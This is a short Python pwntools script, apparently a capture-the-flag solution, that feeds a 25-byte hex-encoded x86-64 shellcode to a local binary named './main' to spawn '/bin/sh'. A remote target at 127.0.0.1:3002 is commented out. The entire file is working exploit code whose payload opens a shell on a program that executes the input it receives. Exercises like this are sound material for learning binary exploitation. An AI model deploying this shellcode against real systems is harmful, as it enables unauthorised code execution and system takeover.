from pwn import *

p = process("./main")
#p = remote("127.0.0.1", 3002)
p.recvuntil(b"give me shellcode and I will execute it (under or equals to 25 bytes):")
# the shellcode using solution.s
payload = b"4831d25248bb2f62696e2f736800534889e74889d6b03b0f05"
payload = bytes.fromhex(payload.decode())
print(len(payload))


p.sendline(payload)

p.interactive()